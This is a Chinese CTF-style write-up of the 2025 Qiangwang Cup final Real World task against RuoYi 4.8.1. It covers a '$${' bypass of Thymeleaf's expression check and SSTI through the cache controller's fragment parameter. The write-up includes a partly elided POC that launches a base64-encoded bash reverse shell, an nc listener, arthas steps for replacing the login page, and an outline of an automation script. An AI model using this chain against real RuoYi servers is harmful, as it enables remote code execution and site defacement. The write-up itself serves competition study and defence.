---
赛事: 强网杯（第九届）
年份: 2025
阶段: 决赛
题目: ruoyi
方向: Web
来源: https://0d000721999.github.io/p/强网s9ruoyiwp/, https://github.com/CTF-Archives/2025-qwbs9-final, https://nese.team/awards/2025
抓取时间: 2026-12-13
完整度: 完整
---

# ruoyi / RW · Web（若依 4.8.1 后台 Thymeleaf SSTI → RCE → 改首页）

> **注意**：线下赛官方未公开正式题面文本。以下为据公开题解（0d000721999《强网s9 ruoyi wp》，2025-11-25）还原的信息。

## 题目形态

- Real World 方向，下发一台虚拟机，虚拟机内用 docker 跑**最新版若依（RuoYi 4.8.1）**。
- 选手可直接登录后台（账号密码由赛方给出）。
- 台上靶机 IP 示例 `192.168.191.110:8080`。

## 目标（两件事）

1. 从后台拿到 **RCE**（起反弹 shell）；
2. 修改站点的 **login 页面**（把首页改成"被攻破"的声明页，证明拿到了服务器控制权）。

> **附件**：线下赛官方未在 GitHub 公开附件。全部赛题附件由 @雾島风起時 提供，共享于百度网盘 `https://pan.baidu.com/s/53vxptLorTbbBJHrAPchfLw`。RW 题目压缩包密码 `qwb2025_433db40863f4297994e976ae96c78344`，AWDU-fox 压缩包密码 `qwb2025_0beada07e3af90ad163525043a08a425`。

## 分析

### 1. Thymeleaf SSTI，以及 4.8.1 新加的检查

若依历史上有多条后台 Thymeleaf 模板注入路径。4.8.1 把 Thymeleaf 从 **3.0.12** 升到了 **3.0.15**，新增了一个检查：

```java
private static boolean containsExpression(final String text) {
    // 遍历字符：
    //   遇到 $ * # @ ~ 之一 -> expInit = true
    //   随后遇到 '{' -> 返回 true（判为表达式）
    //   遇到非空白字符 -> 复位 expInit = false
}
```

也就是说：`${...}`、`#{...}`、`*(...)` 这类**紧邻**的写法会被拦，但 `$${...}`（第一个 `$` 之后跟的是 `$` 而不是 `{`）会让 `expInit` 复位，从而漏过检查——Thymeleaf 解析时 `$${x}` 仍等价于 `'$' + ${x}`。

### 2. 落点：`CacheController#getCacheNames`

源码 `ruoyi-admin/src/main/java/com/ruoyi/web/controller/monitor/CacheController.java`：

```java
@RequiresPermissions("monitor:cache:view")
@PostMapping("/getNames")
public String getCacheNames(String fragment, ModelMap mmap) {
    mmap.put("cacheNames", cacheService.getCacheNames());
    return prefix + "/cache::" + fragment;
}
```

`fragment` 直接拼进视图名，形成 Thymeleaf 片段表达式。配合前面的绕过，用 `__|$${...}|__::.x` 的形式（等价于 `__'$' + ${...}__::.x`）把 SpEL 塞进去。

### 3. POC（起反弹 shell）

```
POST /monitor/cache/getNames?fragment=__%7C%24%24%7B
  ... new org.springframework.expression.spel.standard.SpelExpressionParser()
      .parseExpression("...").getValue() ...
      Runtime.getRuntime().exec("bash -c {echo,<base64>}|{base64,-d}|{bash,-i}")
  ... %7D__%3A%3A.x
```

前面先起 `nc -lvnp <PORT>` 接 shell。

### 4. 改 login 页面：arthas redefine

拿到 shell 后用 **alibaba arthas 4.1.1** 热替换 `SysLoginController`：

```bash
unzip arthas-packaging-4.1.1-bin.zip
cd arthas && ./install-local.sh
java -jar arthas-boot.jar          # 选进程 1
sc -d *SysLoginController*         # 拿 classLoaderHash，例如 21b8d17c
mc -c 21b8d17c SysLoginController.java
redefine -c 21b8d17c /app/com/ruoyi/web/controller/system/SysLoginController.class
```

替换后的 `login` 方法用 `Base64.getDecoder().decode("...")` 直接返回自定义 HTML：

- 标题：`Hack by NISA`
- 正文：`ruoyi is Hacked by NISA`

### 5. 全流程自动化脚本

公开题解附了完整脚本，要素：

- `TARGET_IP = 192.168.191.110`、`TARGET_PORT = 8080`
- `ATTACK_IP` / `ATTACK_PORT`（反弹 shell 回连）、`HTTP_PORT = 8000`（下发 arthas）
- 已登录的 `JSESSIONID`
- `class Soldier(threading.Thread)`：监听反弹 shell，收到后自动 `wget` arthas → `unzip` → `install-local.sh` → `arthas-boot.jar` → `sc -d` → `mc` → `redefine`
- `class FileServer`：`SimpleHTTPRequestHandler` 起在 `HTTP_PORT`

## 脚本

- `exp.py`：SSTI 打点 + 反弹 shell 监听 + arthas 自动 redefine
- `SysLoginController.java`：替换用的 login 方法（Base64 内嵌 HTML）

## flag

> Real World 题，判定为 RCE + 首页被改，无 CTF flag。

## 备注

- 出处：https://0d000721999.github.io/p/强网s9ruoyiwp/ （2025-11-25）。
- 本题以 30.24 分位列线下赛分值榜第 3（solvers 中 incl. suansuan / R1ckyZ 等）。
